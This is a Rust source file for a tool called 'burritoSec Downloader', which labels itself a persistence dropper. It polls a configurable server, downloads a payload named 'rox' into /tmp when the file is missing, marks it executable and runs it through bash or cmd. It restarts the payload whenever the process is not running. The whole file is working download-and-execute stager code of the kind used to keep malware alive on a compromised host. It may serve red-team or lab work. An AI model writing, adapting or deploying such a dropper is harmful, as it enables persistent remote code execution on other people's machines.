use clap::{Arg, Command as ClapCommand};
use tokio::fs::File;
use tokio::io::AsyncWriteExt;
use std::borrow::Cow;
// Unix-only extension trait for chmod-style permissions (see the 0o755 call below)
#[cfg(unix)]
use std::os::unix::fs::PermissionsExt;
use std::process::{Command, Output};
use port_check::*;
use std::time::Duration;
use sysinfo::{System};

/* Function to execute a command. */
fn executecommand(cmd: &String) -> String{

    let (the_shell, the_arg);

    if std::env::consts::OS == "windows" {
        the_shell = "cmd";
        the_arg = "/c";
    } else {
        the_shell = "bash";
        the_arg = "-c";
    }

    let res: Output = Command::new(the_shell)
        .arg(the_arg)
        .arg(cmd)
        .output()
        .unwrap();

    let stdout: Cow<str> = String::from_utf8_lossy(&res.stdout);
    let stderr: Cow<str> = String::from_utf8_lossy(&res.stderr);

    if stderr.is_empty() {
        stdout.to_string()
    } else {
        stderr.to_string()
    }
}

/* Function to check if a file exists. */
fn file_exists(path: &str) -> bool {
    std::path::Path::new(path).exists()
}

/* Function to check if a process is running. */
fn check_process(pname: &str) -> bool {
    let mut system = System::new_all();
    system.refresh_all();

    system.processes().values().any(|process| {
        process.name().eq_ignore_ascii_case(pname)
    })
}

#[tokio::main]
async fn main() -> Result<(), reqwest::Error> {

    let matches = ClapCommand::new("burritoSec Downloader")
        .version(env!("CARGO_PKG_VERSION"))
        .author("Duane Dunston <thedunston@gmail.com>")
        .about("Persistence dropper - downloads and runs payload from server")
        .arg(
            Arg::new("address")
                .short('a')
                .long("address")
                .value_name("ADDRESS")
                .help("Server IP address to download from")
                .default_value("127.0.0.1"),
        )
        .arg(
            Arg::new("port")
                .short('p')
                .long("port")
                .value_name("PORT")
                .help("Server HTTP port")
                .default_value("61180"),
        )
        .arg(
            Arg::new("payload-name")
                .short('n')
                .long("payload-name")
                .value_name("NAME")
                .help("Name of the payload file (local and remote)")
                .default_value("rox"),
        )
        .arg(
            Arg::new("payload-dir")
                .short('d')
                .long("payload-dir")
                .value_name("DIR")
                .help("Directory to store the payload")
                .default_value("/tmp"),
        )
        .arg(
            Arg::new("interval")
                .short('i')
                .long("interval")
                .value_name("SECONDS")
                .help("Check interval in seconds")
                .default_value("5"),
        )
        .get_matches();

    let address = matches.get_one::<String>("address").unwrap();
    let port = matches.get_one::<String>("port").unwrap();
    let payload_name = matches.get_one::<String>("payload-name").unwrap();
    let payload_dir = matches.get_one::<String>("payload-dir").unwrap();
    let interval: u64 = matches.get_one::<String>("interval").unwrap().parse().unwrap_or(5);

    let payload_path = format!("{}/{}", payload_dir.trim_end_matches('/'), payload_name);
    let server_url = format!("http://{}:{}/{}", address, port, payload_name);
    let check_addr = format!("{}:{}", address, port);

    println!("burritoSec Downloader v{}", env!("CARGO_PKG_VERSION"));
    println!("Server: {}", server_url);
    println!("Payload path: {}", payload_path);
    println!("Check interval: {}s", interval);

    loop {
        let is_reachable = is_port_reachable(&check_addr);

        if is_reachable && check_process(payload_name) && file_exists(&payload_path) {
            println!("Payload exists, server reachable, process running.");
            tokio::time::sleep(Duration::from_secs(interval)).await;
            continue;
        } else {
            if file_exists(&payload_path) && !check_process(payload_name) {
                println!("Starting payload.");
                let output = executecommand(&payload_path);
                println!("{}", output);
            } else if !file_exists(&payload_path) {
                println!("Downloading payload from {}.", server_url);

                let response = match reqwest::get(&server_url).await {
                    Ok(r) => r,
                    Err(e) => {
                        eprintln!("Download failed: {}", e);
                        tokio::time::sleep(Duration::from_secs(interval)).await;
                        continue;
                    }
                };

                let mut file = match File::create(&payload_path).await {
                    Ok(f) => f,
                    Err(e) => {
                        eprintln!("Failed to create file {}: {}", payload_path, e);
                        tokio::time::sleep(Duration::from_secs(interval)).await;
                        continue;
                    }
                };

                let bytes = match response.bytes().await {
                    Ok(b) => b,
                    Err(e) => {
                        eprintln!("Failed to read response: {}", e);
                        tokio::time::sleep(Duration::from_secs(interval)).await;
                        continue;
                    }
                };

                if let Err(e) = file.write_all(bytes.as_ref()).await {
                    eprintln!("Failed to write file: {}", e);
                    tokio::time::sleep(Duration::from_secs(interval)).await;
                    continue;
                }

                // Mark the payload executable (Unix only: on Windows a file
                // runs based on its extension, not its permission bits)
                #[cfg(unix)]
                {
                    let _ = std::fs::set_permissions(&payload_path, std::fs::Permissions::from_mode(0o755));
                }

                tokio::time::sleep(Duration::from_secs(2)).await;
                let output = executecommand(&payload_path);
                println!("{}", output);
            }
        }

        tokio::time::sleep(Duration::from_secs(interval)).await;
    }
}
